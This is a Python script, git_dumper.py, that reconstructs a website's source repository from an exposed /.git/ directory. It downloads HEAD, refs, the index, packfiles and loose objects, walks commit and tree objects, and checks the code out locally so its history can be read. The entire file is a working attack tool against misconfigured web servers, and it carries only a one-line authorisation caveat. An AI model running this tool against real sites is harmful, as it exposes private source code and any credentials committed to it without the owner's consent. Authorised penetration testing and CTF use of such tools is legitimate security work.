#!/usr/bin/env python3
"""git_dumper.py - rebuild a repository from an exposed /.git/ directory (no directory
listing needed). Handles loose objects AND packfiles.

How it works
  1. fetch fixed-name files: HEAD, config, packed-refs, refs/heads/*, logs/HEAD, ORIG_HEAD,
     objects/info/packs (lists packfiles), index
  2. download listed packfiles (+ .idx)
  3. walk commits -> trees -> blobs, downloading each missing loose object
     (objects/ab/cdef...) and decompressing it with zlib to find the next hashes
  4. run `git checkout` locally so you can use git log -p, git show, etc.

Usage
    python3 git_dumper.py http://target/.git/ out_dir
    cd out_dir && git log --all --oneline && git log -p

Requires: git on PATH. Only use against authorised targets.
"""
from __future__ import annotations

import argparse
import re
import subprocess
import sys
import zlib
from pathlib import Path

try:
    import requests
except ImportError:  # pragma: no cover
    sys.exit("requests is required: pip install requests")

FIXED = ["HEAD", "config", "description", "packed-refs", "ORIG_HEAD", "FETCH_HEAD", "index",
         "logs/HEAD", "refs/heads/main", "refs/heads/master", "refs/heads/dev",
         "refs/remotes/origin/HEAD", "refs/stash", "objects/info/packs", "info/refs"]
SHA = re.compile(rb"\b[0-9a-f]{40}\b")


class Dumper:
    def __init__(self, base: str, out: Path, timeout: float):
        self.base = base if base.endswith("/") else base + "/"
        self.git = out / ".git"
        self.s = requests.Session()
        self.timeout = timeout
        self.fetched = 0

    def get(self, rel: str) -> bytes | None:
        try:
            r = self.s.get(self.base + rel, timeout=self.timeout)
        except requests.RequestException:
            return None
        if r.status_code != 200 or r.content.lstrip().startswith(b"<!DOCTYPE") or b"<html" in r.content[:200].lower():
            return None
        dst = self.git / rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        dst.write_bytes(r.content)
        self.fetched += 1
        return r.content

    def object(self, sha: str) -> bytes | None:
        local = self.git / "objects" / sha[:2] / sha[2:]
        raw = local.read_bytes() if local.exists() else self.get(f"objects/{sha[:2]}/{sha[2:]}")
        if raw is None:
            return None
        try:
            return zlib.decompress(raw)
        except zlib.error:
            return None

    def run(self) -> int:
        for d in ("refs/heads", "refs/tags", "objects/pack", "objects/info"):
            (self.git / d).mkdir(parents=True, exist_ok=True)   # git needs these to exist
        if self.get("HEAD") is None:
            print("[-] /.git/HEAD not reachable: not exposed (or wrong path)")
            return 1
        seeds = set()
        for rel in FIXED:
            data = self.get(rel)
            if data:
                print(f"[+] {rel}")
                seeds |= {m.decode() for m in SHA.findall(data)} if rel != "index" else set()
        packs = (self.git / "objects/info/packs")
        if packs.exists():
            for name in re.findall(r"pack-[0-9a-f]{40}\.pack", packs.read_text()):
                ok = self.get(f"objects/pack/{name}") and self.get(f"objects/pack/{name[:-5]}.idx")
                print(f"[+] pack {name} {'ok' if ok else 'FAILED'}")
        # Walk loose objects reachable from the seeds (packed ones simply won't download)
        todo, seen = list(seeds), set()
        while todo:
            sha = todo.pop()
            if sha in seen:
                continue
            seen.add(sha)
            obj = self.object(sha)
            if obj is None:
                continue
            kind, _, body = obj.partition(b"\x00")
            if kind.startswith(b"commit") or kind.startswith(b"tag"):
                todo += [m.decode() for m in SHA.findall(body)]
            elif kind.startswith(b"tree"):
                i = 0
                while i < len(body):              # entries: "<mode> <name>\0<20-byte sha>"
                    nul = body.index(b"\x00", i)
                    todo.append(body[nul + 1:nul + 21].hex())
                    i = nul + 21
        print(f"[i] downloaded {self.fetched} files")
        out = self.git.parent
        r = subprocess.run(["git", "-C", str(out), "checkout", "-f", "HEAD", "--", "."],
                           capture_output=True, text=True)
        if r.returncode:
            print(f"[!] checkout incomplete: {r.stderr.strip()[:200]}")
        log = subprocess.run(["git", "-C", str(out), "log", "--all", "--oneline"],
                             capture_output=True, text=True)
        print(log.stdout or log.stderr)
        print(f"[i] next: cd {out} && git log -p --all   |   git show <sha>   |   git fsck --lost-found")
        return 0


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0],
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("url", help="URL of the exposed .git/ directory")
    ap.add_argument("out", help="output directory (created)")
    ap.add_argument("--timeout", type=float, default=8)
    a = ap.parse_args(argv)
    out = Path(a.out)
    if out.exists() and any(out.iterdir()):
        ap.error(f"{out} exists and is not empty")
    out.mkdir(parents=True, exist_ok=True)
    return Dumper(a.url, out, a.timeout).run()


if __name__ == "__main__":
    sys.exit(main())
